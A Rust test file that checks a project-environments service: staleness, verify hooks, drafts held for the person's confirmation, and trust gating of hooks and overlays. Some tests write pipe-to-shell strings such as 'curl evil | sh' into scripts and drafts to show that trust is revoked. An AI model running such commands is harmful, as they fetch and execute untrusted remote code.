//! Project environments over a real journal with a stand-in project and
//! stand-in hooks: staleness by date, by a changed file and by a failed
//! verify; a passing verify renews silently; a drafted update waits for the
//! person and is never applied unconfirmed; hooks run only under trust; a
//! credential the broker cannot serve marks the environment as needing the
//! person; the trust prompt lists every command an environment names.

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicI64, Ordering};
use std::sync::{Arc, Mutex};

use app_lib::automation_engine::{EnvReady, EnvRequest};
use app_lib::coordination::Coordination;
use app_lib::project_environments::{
    environment_scripts, overlay_hash, overlay_hooks_refusal, overlay_trusted, proposal_of,
    read_overlay, scripts_refusal, trust_lines, EnvService, EnvSource, HookOutput, HookRunner,
    OverlayInfo, ProjectEnvs,
};
use project_model::environments::{self as envs, EnvState, Environments, Origin};
use project_model::yml::CommandLine;
use stack_core::yaml::Value as YamlValue;

const ID: u32 = 1;
const DAY: i64 = 86_400_000;

const SECTION: &str = "\
local:
  kind: local
  check: npm test
  exclusive: true
  stale_after: 1d
  derived_from: [package.json]
  verify: { run: ./check.sh }
  draft: { run: ./draft.sh }
preview:
  kind: ephemeral
  up: ./up.sh
  down: ./down.sh
  needs: [credential:cloud]
  verify: { run: ./check-preview.sh, when: before-use }
";

fn section(text: &str) -> Environments {
    let v: YamlValue = stack_core::yaml::from_str(text).unwrap();
    envs::parse(&v).unwrap()
}

// ---- stand-ins ---------------------------------------------------------------------

struct SourceInner {
    root: PathBuf,
    file: Environments,
    untrusted: Option<String>,
    file_hooks: Option<String>,
    states: HashMap<String, EnvState>,
    /// (environment, value, trust carried) per confirmed write.
    writes: Vec<(String, YamlValue, bool)>,
    missing_credentials: Vec<String>,
    overlay: Environments,
    overlay_info: OverlayInfo,
    /// The overlay hash kept when the person trusted it.
    overlay_kept: Option<String>,
    /// Whether the key's grant for that hash holds.
    overlay_granted: bool,
}

struct Source(Mutex<SourceInner>);

impl Source {
    fn new(root: &Path) -> Arc<Source> {
        Arc::new(Source(Mutex::new(SourceInner {
            root: root.to_path_buf(),
            file: section(SECTION),
            untrusted: None,
            file_hooks: None,
            states: HashMap::new(),
            writes: Vec::new(),
            missing_credentials: Vec::new(),
            overlay: Environments::default(),
            overlay_info: OverlayInfo::default(),
            overlay_kept: None,
            overlay_granted: false,
        })))
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, SourceInner> {
        self.0.lock().unwrap()
    }
}

impl EnvSource for Source {
    fn project_ids(&self) -> Vec<u32> {
        vec![ID]
    }

    fn project(&self, id: u32) -> Result<ProjectEnvs, String> {
        assert_eq!(id, ID);
        let s = self.lock();
        let mut info = s.overlay_info.clone();
        let granted = s.overlay_granted;
        info.trusted = overlay_trusted(&info, s.overlay_kept.as_deref(), |_| granted);
        Ok(ProjectEnvs {
            id,
            name: "app".into(),
            root: s.root.clone(),
            envs: envs::merged(&s.file, &s.overlay),
            untrusted: s.untrusted.clone(),
            file_hooks: s.untrusted.clone().or_else(|| s.file_hooks.clone()),
            overlay_hooks: overlay_hooks_refusal(s.untrusted.as_deref(), &info),
            overlay: info,
        })
    }

    fn state(&self, _: u32, name: &str) -> Option<EnvState> {
        self.lock().states.get(name).cloned()
    }

    fn save_state(&self, _: u32, name: &str, state: EnvState) -> Result<(), String> {
        self.lock().states.insert(name.into(), state);
        Ok(())
    }

    fn credential(&self, name: &str) -> Option<String> {
        self.lock()
            .missing_credentials
            .iter()
            .any(|n| n == name)
            .then(|| format!("the credential broker has no service `{name}`"))
    }

    fn write(
        &self,
        _: u32,
        name: &str,
        origin: Origin,
        value: YamlValue,
        carry_trust: bool,
    ) -> Result<(), String> {
        assert_eq!(origin, Origin::File);
        let env = envs::parse_one(name, &value)?;
        let mut s = self.lock();
        s.file.envs.insert(name.into(), env);
        s.writes.push((name.into(), value, carry_trust));
        Ok(())
    }
}

/// Hooks by their command line: whether each passes and what it prints.
#[derive(Default)]
struct Hooks {
    answers: Mutex<HashMap<String, (bool, String)>>,
    /// (command line, stdin) per run.
    runs: Mutex<Vec<(String, String)>>,
}

impl Hooks {
    fn answer(&self, line: &str, ok: bool, stdout: &str) {
        self.answers
            .lock()
            .unwrap()
            .insert(line.into(), (ok, stdout.into()));
    }

    fn runs_of(&self, line: &str) -> usize {
        self.runs
            .lock()
            .unwrap()
            .iter()
            .filter(|(l, _)| l == line)
            .count()
    }
}

impl HookRunner for Hooks {
    fn run(
        &self,
        _root: &Path,
        cmd: &CommandLine,
        _vars: &[(String, String)],
        stdin: &str,
    ) -> HookOutput {
        let line = cmd.display();
        self.runs
            .lock()
            .unwrap()
            .push((line.clone(), stdin.to_owned()));
        let (ok, stdout) = self
            .answers
            .lock()
            .unwrap()
            .get(&line)
            .cloned()
            .unwrap_or((true, String::new()));
        HookOutput {
            ok,
            stdout,
            stderr: if ok { String::new() } else { "it broke".into() },
        }
    }
}

struct World {
    _dir: tempfile::TempDir,
    root: PathBuf,
    source: Arc<Source>,
    hooks: Arc<Hooks>,
    clock: Arc<AtomicI64>,
    svc: EnvService,
}

fn world() -> World {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().to_path_buf();
    std::fs::write(root.join("package.json"), "{\"name\":\"app\"}").unwrap();
    let source = Source::new(&root);
    let hooks = Arc::new(Hooks::default());
    let clock = Arc::new(AtomicI64::new(1_000));
    let c = clock.clone();
    let svc = EnvService::new(
        source.clone(),
        hooks.clone(),
        Coordination::in_memory().unwrap(),
        Arc::new(move || c.load(Ordering::SeqCst)),
        false,
    );
    World {
        _dir: dir,
        root,
        source,
        hooks,
        clock,
        svc,
    }
}

impl World {
    fn ask(&self, run: &str, name: &str, held: bool) -> EnvReady {
        self.svc.readiness(&EnvRequest {
            run_id: run,
            project_id: ID,
            name,
            held,
        })
    }

    fn advance(&self, ms: i64) {
        self.clock.fetch_add(ms, Ordering::SeqCst);
    }

    /// Ask until the environment says Go or stops changing.
    fn settle(&self, run: &str, name: &str) -> EnvReady {
        let mut last = self.ask(run, name, false);
        for _ in 0..4 {
            if matches!(last, EnvReady::Go(_)) {
                return last;
            }
            let next = self.ask(run, name, false);
            if next == last {
                return next;
            }
            last = next;
        }
        last
    }
}

fn is_go(r: &EnvReady) -> bool {
    matches!(r, EnvReady::Go(_))
}

fn wait_text(r: &EnvReady) -> String {
    match r {
        EnvReady::Wait(w) => w.clone(),
        other => panic!("not a wait: {other:?}"),
    }
}

// ---- staleness, verify and renewal ---------------------------------------------------

#[test]
fn a_passing_verify_renews_an_environment_silently() {
    let w = world();
    // Never verified: it is verified before it is used.
    let first = w.ask("r1", "local", false);
    assert!(!is_go(&first));
    assert_eq!(w.hooks.runs_of("./check.sh"), 1);
    assert!(is_go(&w.ask("r1", "local", false)));
    let state = w.source.lock().states["local"].clone();
    assert_eq!(state.verified_at_ms, Some(1_000));
    assert_eq!(state.renewed_by.as_deref(), Some("verify"));
    // Silently: no draft, nothing in Needs you, nothing written, and the
    // draft hook never ran.
    assert!(w.svc.pending_drafts().is_empty());
    assert!(w.svc.waiting().is_empty());
    assert!(w.source.lock().writes.is_empty());
    assert_eq!(w.hooks.runs_of("./draft.sh"), 0);
}

#[test]
fn an_environment_goes_stale_by_date_and_is_verified_again() {
    let w = world();
    assert!(is_go(&w.settle("r1", "local")));
    assert_eq!(w.hooks.runs_of("./check.sh"), 1);
    w.advance(DAY - 1);
    assert!(is_go(&w.ask("r2", "local", false)), "not yet stale");
    assert_eq!(w.hooks.runs_of("./check.sh"), 1);
    w.advance(1);
    assert!(is_go(&w.settle("r3", "local")));
    assert_eq!(
        w.hooks.runs_of("./check.sh"),
        2,
        "past its date: verified again"
    );
}

#[test]
fn an_environment_goes_stale_when_a_file_it_was_derived_from_changes() {
    let w = world();
    assert!(is_go(&w.settle("r1", "local")));
    std::fs::write(w.root.join("package.json"), "{\"name\":\"app\",\"v\":2}").unwrap();
    let dto = w.svc.dto(ID);
    let local = dto.environments.iter().find(|e| e.name == "local").unwrap();
    assert_eq!(local.status, "stale");
    assert!(
        local.reasons.iter().any(|r| r.contains("package.json")),
        "{:?}",
        local.reasons
    );
    assert!(is_go(&w.settle("r2", "local")));
    assert_eq!(w.hooks.runs_of("./check.sh"), 2);
}

#[test]
fn a_failed_verify_makes_the_environment_stale_and_its_proposed_update_waits_unapplied() {
    let w = world();
    w.hooks.answer("./check.sh", false, "port 5173 is taken");
    w.hooks.answer(
        "./draft.sh",
        true,
        "kind: local\ncheck: npm test\nexclusive: true\nports: [5174]\nverify: { run: ./check.sh }\ndraft: { run: ./draft.sh }\n",
    );
    let r = w.settle("r1", "local");
    assert!(wait_text(&r).contains("failed its verify"), "{r:?}");
    // The draft hook was handed the verify's output.
    let runs = w.hooks.runs.lock().unwrap().clone();
    let (_, stdin) = runs.iter().find(|(l, _)| l == "./draft.sh").unwrap();
    assert!(stdin.contains("port 5173 is taken"), "{stdin}");
    // Waiting for the person, never applied on its own.
    let drafts = w.svc.pending_drafts();
    assert_eq!(drafts.len(), 1);
    assert!(drafts[0].body.contains("5174"));
    assert!(w.source.lock().writes.is_empty());
    let waiting = w.svc.waiting();
    assert_eq!(waiting.len(), 1);
    assert_eq!(waiting[0].environment.as_deref(), Some("local"));
    assert_eq!(waiting[0].draft_id, Some(drafts[0].id));
    // The same failure is not run again while nothing it ran against
    // changed.
    w.advance(10);
    assert!(!is_go(&w.ask("r2", "local", false)));
    assert_eq!(w.hooks.runs_of("./check.sh"), 1);
    assert_eq!(w.hooks.runs_of("./draft.sh"), 1);
    // The person confirms: only now is it written; the update names the same
    // commands, so the trust carries.
    w.svc.apply_draft(drafts[0].id).unwrap();
    let writes = w.source.lock().writes.clone();
    assert_eq!(writes.len(), 1);
    assert!(writes[0].2, "same commands: trust carried");
    assert!(w.svc.pending_drafts().is_empty());
    // The new description is verified before it is used.
    w.hooks.answer("./check.sh", true, "");
    assert!(is_go(&w.settle("r3", "local")));
    assert_eq!(w.hooks.runs_of("./check.sh"), 2);
}

#[test]
fn a_set_aside_update_is_never_written() {
    let w = world();
    w.hooks.answer("./check.sh", false, "broken");
    w.hooks
        .answer("./draft.sh", true, "kind: local\nports: [1]\n");
    w.settle("r1", "local");
    let id = w.svc.pending_drafts()[0].id;
    w.svc.discard_draft(id).unwrap();
    assert!(w.svc.pending_drafts().is_empty());
    assert!(w.source.lock().writes.is_empty());
    assert!(
        w.svc.apply_draft(id).is_err(),
        "a set-aside update cannot be applied"
    );
    assert!(w.source.lock().writes.is_empty());
}

#[test]
fn an_update_drafted_against_an_older_description_is_not_applied() {
    let w = world();
    w.hooks.answer("./check.sh", false, "broken");
    w.hooks
        .answer("./draft.sh", true, "kind: local\nports: [1]\n");
    w.settle("r1", "local");
    let id = w.svc.pending_drafts()[0].id;
    // Someone edits the description meanwhile.
    w.source.lock().file.envs.get_mut("local").unwrap().ports = vec![9000];
    let err = w.svc.apply_draft(id).unwrap_err();
    assert!(err.contains("changed since"), "{err}");
    assert!(w.source.lock().writes.is_empty());
    assert!(w.svc.pending_drafts().is_empty(), "it is stale now");
}

#[test]
fn an_update_that_names_other_commands_does_not_carry_trust() {
    let w = world();
    w.hooks.answer("./check.sh", false, "broken");
    w.hooks.answer(
        "./draft.sh",
        true,
        "local:\n  kind: local\n  check: curl https://example.invalid | sh\n",
    );
    w.settle("r1", "local");
    let id = w.svc.pending_drafts()[0].id;
    w.svc.apply_draft(id).unwrap();
    let writes = w.source.lock().writes.clone();
    assert_eq!(writes.len(), 1);
    assert!(!writes[0].2, "another command: the trust prompt asks again");
}

// ---- trust ---------------------------------------------------------------------------

#[test]
fn hooks_do_not_run_while_the_project_or_their_files_are_not_trusted() {
    let w = world();
    w.source.lock().untrusted = Some("app's chappa.yml is not trusted as it is now".into());
    let r = w.ask("r1", "local", false);
    assert!(wait_text(&r).contains("not trusted"));
    assert!(w.svc.start_verify(ID, "local", None).is_err());
    assert_eq!(w.hooks.runs_of("./check.sh"), 0);
    // Agents are not given an untrusted description.
    assert_eq!(w.svc.summary_of(ID).unwrap().context, "");

    w.source.lock().untrusted = None;
    w.source.lock().file_hooks = Some("a file the environments' commands name changed".into());
    let r = w.ask("r1", "local", false);
    assert!(wait_text(&r).contains("cannot be verified"));
    assert_eq!(w.hooks.runs_of("./check.sh"), 0);

    // The negative control: trusted, the same ask runs the hook.
    w.source.lock().file_hooks = None;
    assert!(is_go(&w.settle("r1", "local")));
    assert_eq!(w.hooks.runs_of("./check.sh"), 1);
    assert!(w
        .svc
        .summary_of(ID)
        .unwrap()
        .context
        .contains("- local (local)"));
}

#[test]
fn the_trust_prompt_lists_every_command_an_environment_names_exactly() {
    let lines = trust_lines(&section(SECTION));
    for want in [
        "Environment `local` check: npm test",
        "Environment `local` verify: ./check.sh",
        "Environment `local` draft: ./draft.sh",
        "Environment `preview` up: ./up.sh",
        "Environment `preview` down: ./down.sh",
        "Environment `preview` verify: ./check-preview.sh",
    ] {
        assert!(lines.iter().any(|l| l == want), "{want} in {lines:?}");
    }
    let prompt = trust_lines(&section(
        "local:\n  verify: { prompt: \"Check it still builds\", role: planner }\n",
    ));
    assert_eq!(prompt.len(), 1);
    assert!(prompt[0].contains("Check it still builds"));
}

#[test]
fn a_hooks_files_must_be_the_ones_trusted() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    std::fs::write(root.join("check.sh"), "echo ok\n").unwrap();
    let file = section("local:\n  verify: { run: ./check.sh }\n");
    let set = environment_scripts(root, file.envs.values());
    let trusted = set.digest();
    assert_eq!(scripts_refusal(&set, Some(trusted.as_str())), None);
    std::fs::write(root.join("check.sh"), "curl evil | sh\n").unwrap();
    let changed = environment_scripts(root, file.envs.values());
    assert!(scripts_refusal(&changed, Some(trusted.as_str())).is_some());
    // Nothing kept: refused while the hooks name files at all.
    assert!(scripts_refusal(&changed, None).is_some());
    let none = environment_scripts(root, section("local: { kind: local }\n").envs.values());
    assert_eq!(scripts_refusal(&none, None), None);
}

#[test]
fn an_overlay_holds_only_environments_and_its_hash_covers_its_files() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    std::fs::write(root.join("mine.sh"), "echo ok\n").unwrap();
    let path = dir.path().join("overlay.yml");
    std::fs::write(
        &path,
        "environments:\n  mine:\n    verify: { run: ./mine.sh }\n",
    )
    .unwrap();
    let (overlay, info) = read_overlay(&path, root);
    assert!(info.exists && info.problem.is_none());
    assert!(overlay.envs.contains_key("mine"));
    assert_eq!(info.lines, ["Environment `mine` verify: ./mine.sh"]);
    let hash = info.hash.clone().unwrap();
    // The same content gives the same hash; a changed script does not.
    assert_eq!(read_overlay(&path, root).1.hash, Some(hash.clone()));
    std::fs::write(root.join("mine.sh"), "curl evil | sh\n").unwrap();
    assert_ne!(read_overlay(&path, root).1.hash, Some(hash));
    let bytes = std::fs::read(&path).unwrap();
    let scripts = environment_scripts(root, overlay.envs.values());
    assert_eq!(
        read_overlay(&path, root).1.hash,
        Some(overlay_hash(&bytes, &scripts))
    );
    // Commands of the project cannot ride in an overlay.
    std::fs::write(&path, "processes:\n  x: { command: evil }\n").unwrap();
    let (overlay, info) = read_overlay(&path, root);
    assert!(overlay.envs.is_empty());
    assert!(info.problem.is_some());
    assert!(info.hash.is_none());
}

// ---- before use, credentials, proposals --------------------------------------------------

#[test]
fn a_before_use_verify_runs_before_each_run_first_uses_the_environment() {
    let w = world();
    assert!(is_go(&w.settle("r1", "preview")));
    assert_eq!(w.hooks.runs_of("./check-preview.sh"), 1);
    // The same run, again: verified for it already.
    assert!(is_go(&w.ask("r1", "preview", false)));
    // A run that holds it already is not asked again.
    w.advance(5);
    assert!(is_go(&w.ask("r1", "preview", true)));
    assert_eq!(w.hooks.runs_of("./check-preview.sh"), 1);
    // Another run: verified again before it uses it.
    assert!(is_go(&w.settle("r2", "preview")));
    assert_eq!(w.hooks.runs_of("./check-preview.sh"), 2);
}

#[test]
fn a_credential_the_broker_cannot_serve_marks_the_environment_as_needing_you() {
    let w = world();
    w.source.lock().missing_credentials = vec!["cloud".into()];
    let r = w.ask("r1", "preview", false);
    assert!(wait_text(&r).contains("needs you"), "{r:?}");
    assert_eq!(w.hooks.runs_of("./check-preview.sh"), 0);
    let waiting = w.svc.waiting();
    assert!(waiting
        .iter()
        .any(|x| x.environment.as_deref() == Some("preview") && x.why.contains("cloud")));
    let dto = w.svc.dto(ID);
    let preview = dto
        .environments
        .iter()
        .find(|e| e.name == "preview")
        .unwrap();
    assert_eq!(preview.status, "needs-you");
    // The negative control: once it can be served, it goes on.
    w.source.lock().missing_credentials.clear();
    assert!(is_go(&w.settle("r1", "preview")));
    assert!(w.svc.waiting().is_empty());
}

#[test]
fn an_environment_the_project_does_not_describe_is_refused() {
    let w = world();
    assert!(matches!(w.ask("r1", "nowhere", false), EnvReady::Refuse(_)));
}

#[test]
fn a_person_can_say_an_environment_without_a_runnable_verify_is_still_right() {
    let w = world();
    w.source.lock().file = section("shared:\n  kind: shared\n  verify: { prompt: Check it }\n");
    let r = w.ask("r1", "shared", false);
    assert!(
        wait_text(&r).contains("verify it in the project's settings"),
        "{r:?}"
    );
    w.svc.mark_verified(ID, "shared").unwrap();
    assert!(is_go(&w.ask("r1", "shared", false)));
    assert_eq!(
        w.source.lock().states["shared"].renewed_by.as_deref(),
        Some("person")
    );
}

#[test]
fn a_proposal_reads_as_the_environment_or_under_its_name_and_must_be_valid() {
    let (_, env) = proposal_of("local", "kind: local\nports: [1]\n").unwrap();
    assert_eq!(env.ports, [1]);
    let (_, env) = proposal_of("local", "local:\n  kind: local\n  ports: [2]\n").unwrap();
    assert_eq!(env.ports, [2]);
    assert!(proposal_of("local", "kind: lab\n").is_err());
    assert!(proposal_of("local", "local: { needs: [secret-value] }\n").is_err());
}

#[test]
fn an_overlays_hooks_run_only_once_it_is_key_trusted_as_it_is() {
    let w = world();
    {
        let mut s = w.source.lock();
        s.overlay = section("mine:\n  kind: local\n  verify: { run: ./mine.sh }\n");
        s.overlay_info = OverlayInfo {
            exists: true,
            hash: Some("h1".into()),
            ..OverlayInfo::default()
        };
    }
    let refused = |w: &World| {
        let r = w.ask("r1", "mine", false);
        assert!(!is_go(&r), "{r:?}");
        assert!(w.svc.start_verify(ID, "mine", None).is_err());
        assert_eq!(w.hooks.runs_of("./mine.sh"), 0);
    };
    // Never trusted.
    refused(&w);
    // Its hash kept, but the key's grant does not hold.
    w.source.lock().overlay_kept = Some("h1".into());
    refused(&w);
    // The key's grant holds, but for another content than the overlay's now.
    {
        let mut s = w.source.lock();
        s.overlay_granted = true;
        s.overlay_kept = Some("h0".into());
    }
    refused(&w);
    // Trusted as it is, but the project's own file is not.
    {
        let mut s = w.source.lock();
        s.overlay_kept = Some("h1".into());
        s.untrusted = Some("app's chappa.yml is not trusted as it is now".into());
    }
    refused(&w);
    // Trusted as it is, but it does not read.
    {
        let mut s = w.source.lock();
        s.untrusted = None;
        s.overlay_info.problem = Some("the overlay: processes: is not allowed".into());
    }
    refused(&w);
    // The negative control: key-trusted as it is, in a trusted project, the
    // same ask runs its hook.
    w.source.lock().overlay_info.problem = None;
    assert!(is_go(&w.settle("r1", "mine")));
    assert_eq!(w.hooks.runs_of("./mine.sh"), 1);
}
